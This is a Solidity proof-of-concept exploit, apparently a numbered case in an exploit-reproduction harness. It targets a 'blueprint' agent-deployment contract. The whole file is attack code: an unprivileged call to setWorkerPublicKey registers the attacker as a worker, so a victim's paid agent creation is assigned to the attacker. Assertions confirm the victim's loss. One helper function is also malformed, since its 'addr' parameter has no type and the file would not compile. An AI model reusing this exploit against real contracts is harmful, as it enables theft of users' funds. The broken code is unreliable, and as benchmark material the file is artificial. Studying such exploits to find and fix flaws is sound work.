// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L00_r2 is ExhibitHarness {
    function _contains(address[] memory arr, addr) internal pure returns (bool) {
        for (uint256 i = 0; i < arr.length; i++) {
            if (arr[i] == addr) {
                return true;
            }
        }
        return false;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        address attacker = vm.addr(0xB0B);
        address victim = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 cost = 100 ether;
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 workersBefore = blueprint.getWorkerAddresses().length;
        bool bypassOk = _bypass(
            "unprivilegedSetWorkerPublicKey",
            address(blueprint),
            abi.encodeWithSignature("setWorkerPublicKey(bytes)", bytes(hex"deadbeef"))
        );
        assertTrue(bypassOk, "setWorkerPublicKey bypass failed");
        assertGt(blueprint.getWorkerAddresses().length, workersBefore, "worker was not registered");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(bytes(hex"cafebabe"));

        assertTrue(_contains(blueprint.getWorkerAddresses(), attacker), "attacker not listed as worker");

        bytes32 projectId = keccak256(abi.encodePacked("victim-project", victim, block.timestamp));
        uint256 victimBalBefore = mockToken.balanceOf(victim);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            attacker,
            "app.crestal.network",
            address(mockToken)
        );

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "attacker is not assigned as worker");
        assertEq(victimBalBefore - mockToken.balanceOf(victim), cost, "victim did not lose payment");
    }
}
